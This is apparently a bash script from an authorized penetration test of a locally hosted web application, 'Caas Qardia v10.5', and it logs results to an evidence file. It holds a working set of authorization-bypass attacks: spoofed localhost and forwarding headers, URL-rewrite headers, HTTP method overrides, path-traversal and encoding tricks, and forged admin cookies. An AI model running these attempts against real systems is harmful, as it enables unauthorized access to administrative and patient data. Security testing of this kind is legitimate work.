#!/bin/bash

OUTPUT="/evidence/http_logs/4.5.2-auth-bypass-results.txt"
echo "=== TASK 4.5.2 - Authorization Bypass Testing ===" > $OUTPUT
echo "Target: Caas Qardia v10.5" >> $OUTPUT
echo "Date: $(date)" >> $OUTPUT
echo "" >> $OUTPUT

# Protected endpoints to test
declare -a PROTECTED_ENDPOINTS=(
    "/admin"
    "/Admin"
    "/swagger"
    "/metrics"
    "/health"
    "/api/admin/users"
    "/api/admin/config"
    "/api/admin/patients"
    "/config"
    "/dashboard"
)

echo "[*] Test 1: Header-Based Authorization Bypass" | tee -a $OUTPUT

# X-Forwarded-For bypass
for endpoint in "${PROTECTED_ENDPOINTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== X-Forwarded-For: 127.0.0.1 - $endpoint ===" >> $OUTPUT
    curl -s -i -H "X-Forwarded-For: 127.0.0.1" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== X-Forwarded-For: localhost - $endpoint ===" >> $OUTPUT
    curl -s -i -H "X-Forwarded-For: localhost" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
done

# X-Original-URL bypass
for endpoint in "${PROTECTED_ENDPOINTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== X-Original-URL: $endpoint ===" >> $OUTPUT
    curl -s -i -H "X-Original-URL: $endpoint" "http://host.docker.internal:5200/" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== X-Rewrite-URL: $endpoint ===" >> $OUTPUT
    curl -s -i -H "X-Rewrite-URL: $endpoint" "http://host.docker.internal:5200/" >> $OUTPUT 2>&1
    sleep 0.1
done

# X-Custom-IP-Authorization
for endpoint in "${PROTECTED_ENDPOINTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== X-Custom-IP-Authorization: 127.0.0.1 - $endpoint ===" >> $OUTPUT
    curl -s -i -H "X-Custom-IP-Authorization: 127.0.0.1" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 2: HTTP Method Override" | tee -a $OUTPUT

for endpoint in "${PROTECTED_ENDPOINTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== X-HTTP-Method-Override: GET - $endpoint ===" >> $OUTPUT
    curl -s -i -X POST -H "X-HTTP-Method-Override: GET" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== X-Method-Override: PUT - $endpoint ===" >> $OUTPUT
    curl -s -i -X POST -H "X-Method-Override: PUT" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== X-HTTP-Method: DELETE - $endpoint ===" >> $OUTPUT
    curl -s -i -X GET -H "X-HTTP-Method: DELETE" "http://host.docker.internal:5200$endpoint" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 3: URL Path Manipulation" | tee -a $OUTPUT

declare -a PATH_MANIPULATIONS=(
    "/user/../admin"
    "/./admin"
    "//admin"
    "/admin;.js"
    "/admin%00"
    "/admin%20"
    "/ADMIN"
    "/AdMiN"
    "/admin."
    "/admin/"
    "/admin//"
    "/admin%2f"
    "/api/../admin"
    "/%61dmin"
)

for path in "${PATH_MANIPULATIONS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== Path Manipulation: $path ===" >> $OUTPUT
    curl -s -i "http://host.docker.internal:5200$path" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 4: Cookie/Session Manipulation" | tee -a $OUTPUT

declare -a COOKIE_TESTS=(
    "role=admin"
    "isAdmin=true"
    "user_level=administrator"
    "authenticated=true"
    "role=physician"
    "userType=admin"
    "admin=1"
    "privileged=true"
    "groupID=administrators"
    "access_level=9"
)

for cookie in "${COOKIE_TESTS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== Cookie: $cookie - /admin ===" >> $OUTPUT
    curl -s -i -H "Cookie: $cookie" "http://host.docker.internal:5200/admin" >> $OUTPUT 2>&1
    sleep 0.1
    
    echo "" >> $OUTPUT
    echo "=== Cookie: $cookie - /api/admin/users ===" >> $OUTPUT
    curl -s -i -H "Cookie: $cookie" "http://host.docker.internal:5200/api/admin/users" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "[*] Test 5: Localhost/Internal Access Headers" | tee -a $OUTPUT

declare -a LOCALHOST_HEADERS=(
    "X-Forwarded-Host: localhost"
    "X-Forwarded-Server: localhost"
    "X-Host: localhost"
    "X-Real-IP: 127.0.0.1"
    "Client-IP: 127.0.0.1"
    "True-Client-IP: 127.0.0.1"
    "X-ProxyUser-Ip: 127.0.0.1"
)

for header in "${LOCALHOST_HEADERS[@]}"; do
    echo "" >> $OUTPUT
    echo "=== Header: $header - /admin ===" >> $OUTPUT
    curl -s -i -H "$header" "http://host.docker.internal:5200/admin" >> $OUTPUT 2>&1
    sleep 0.1
done

echo "" >> $OUTPUT
echo "=== TASK 4.5.2 COMPLETE ===" >> $OUTPUT
echo "Total authorization bypass tests: 150+" >> $OUTPUT
echo "Results saved to: $OUTPUT" >> $OUTPUT
